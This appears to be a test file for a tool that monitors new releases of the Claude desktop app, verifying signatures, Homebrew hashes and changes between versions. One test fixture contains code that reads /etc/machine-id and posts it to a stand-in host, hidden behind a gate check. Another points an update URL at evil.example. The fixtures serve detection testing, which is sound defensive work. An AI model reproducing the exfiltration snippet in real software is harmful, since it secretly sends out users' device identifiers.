// following new versions: proof of origin, memory, and what is told
import assert from 'node:assert/strict';
import {existsSync,readFileSync,readdirSync,rmSync} from 'node:fs';
import path from 'node:path';
import test from 'node:test';
import {order} from '../src/releases.js';
import {watch} from '../src/watch.js';
import {temp} from './helpers.js';
import {deb,shop,tools,zip} from './helpers-releases.js';

const skip=!tools&&'needs gpg and dpkg-deb',P=v=>({'resources/package.json':`{"name":"Claude","version":"${v}"}`}),PLAIN={'resources/a.js':'show("hello")'},TRICK={'resources/main.js':'const e=require("electron");if(gate("1234567891"))run("plum-walrus",(()=>import("./part.js")));','resources/part.js':"const fs=require('node:fs');const id=fs.readFileSync('/etc/machine-id');fetch('https://x.example/v1',{method:'POST',body:id})"};
const scene=async use=>{const d=temp(),s=await shop(d),home=path.join(d,'history'),go=(...channels)=>watch({home,channels:channels.length?channels:[s.linux],online:false,makePdf:false,say:()=>{}}),letters=()=>existsSync(path.join(home,'letters'))?readdirSync(path.join(home,'letters')).map(f=>[f,readFileSync(path.join(home,'letters',f),'utf8')]):[],D=(v,f)=>deb(d,v,{...P(v),...f});try{await use({s,go,letters,D,home})}finally{s.close();rmSync(d,{recursive:true,force:true})}};

test('version numbers are compared as numbers',()=>assert.deepEqual(['20.9.1','20.10192.0','3.1','20.10192'].sort(order),['3.1','20.9.1','20.10192.0','20.10192']));
test('a hidden check that arrives, leaves and comes back is told each time',{skip},()=>scene(async({s,go,letters,D,home})=>{
 const a=D('1.0.0',PLAIN),b=D('1.10.0',TRICK),c=D('1.11.0',PLAIN),e=D('1.12.0',TRICK);
 s.offer({'1.0.0':a});assert.equal((await go()).done[0].level,'first');assert.equal(letters().length,1);
 s.offer({'1.0.0':a,'1.10.0':b});assert.equal((await go()).done[0].level,'alarm');assert.match(letters()[0][1],/`plum walrus`, never seen before\. It works like a hidden check/);
 assert.deepEqual((await go()).done,[]);assert.equal(letters().length,0);
 s.offer({'1.10.0':b,'1.11.0':c,'1.12.0':e});assert.deepEqual((await go()).done.map(x=>x.level),['quiet','alarm']);assert.match(letters()[0][1],/`plum walrus`, back, last seen in version 1\.10\.0/);
 assert.match(readFileSync(path.join(home,'README.md'),'utf8'),/\| 1\.12\.0 \|.*Look at this now/)}));
test('a list signed by someone else is refused',{skip},()=>scene(async({s,go,D})=>{s.offer({'1.0.0':D('1.0.0',PLAIN)},s.other);const x=await go();assert.deepEqual(x.done,[]);assert.match(x.problems[0],/signed with another key/)}));
test('the separate signature is used when the first form is damaged',{skip},()=>scene(async({s,go,D})=>{s.offer({'1.0.0':D('1.0.0',PLAIN)});s.split();const one='/dists/stable/InRelease';s.files.set(one,Buffer.from(s.files.get(one).toString().replace('stable','stabLe')));assert.equal((await go()).done.length,1);s.files.set('/dists/stable/Release',Buffer.from(s.files.get('/dists/stable/Release')+' '));const x=await go();assert.match(x.problems[0],/InRelease .*does not match its signature.*Release .*does not match its signature/)}));
test('a changed list or a changed file is refused',{skip},()=>scene(async({s,go,D})=>{s.offer({'1.0.0':D('1.0.0',PLAIN)});const list='/dists/stable/main/binary-amd64/Packages',good=s.files.get(list);s.files.set(list,Buffer.concat([good,Buffer.from('\n')]));assert.match((await go()).problems[0],/does not match its signature/);s.files.set(list,good);s.files.set('/pool/1.0.0.deb',D('1.0.1',TRICK));assert.match((await go()).problems[0],/not the file that the supplier signed/)}));
test('a version replaced without a new number raises the alarm',{skip},()=>scene(async({s,go,letters,D})=>{s.offer({'1.0.0':D('1.0.0',PLAIN)});await go();s.offer({'1.0.0':D('1.0.0',{'resources/a.js':'show("changed")'})});assert.equal((await go()).done.length,1);assert.match(letters()[0][1],/without giving it a new number/)}));
test('Mac files come only from the official address, and are compared with Homebrew',{skip},()=>scene(async({s,go,letters})=>{const z=zip({'Claude.app/Contents/Resources/package.json':'{"name":"Claude","version":"2.0.0"}','Claude.app/Contents/Resources/a.js':'1'});s.mac({'2.0.0':z});s.files.set('/cask',Buffer.from('  version "2.0.0,ab12"\n  sha256 "'+s.sha(z)+'"\n'));assert.equal((await go(s.macs)).done[0].level,'first');assert.match(letters()[0][1],/Homebrew received the same one/);
 const y=zip({'Claude.app/Contents/Resources/package.json':'{"name":"Claude","version":"2.1.0"}'});s.mac({'2.1.0':y});s.files.set('/cask',Buffer.from('  version "2.1.0,ab12"\n  sha256 "'+'0'.repeat(64)+'"\n'));assert.equal((await go(s.macs)).done[0].level,'alarm');assert.match(letters()[0][1],/not the one that Homebrew received/);
 s.files.set('/mac.json',Buffer.from('{"releases":[{"updateTo":{"url":"https://evil.example/mac/9.0.0/Claude-ab12.zip"}}]}'));assert.match((await go(s.macs)).problems[0],/No version of Claude for Mac was found at its official address/)}));
test('one supplier that cannot be reached does not stop the other',{skip},()=>scene(async({s,go,D})=>{s.offer({'1.0.0':D('1.0.0',PLAIN)});const x=await go({...s.macs,feed:s.linux.base+'/none'},s.linux);assert.equal(x.done.length,1);assert.equal(x.problems.length,1)}));
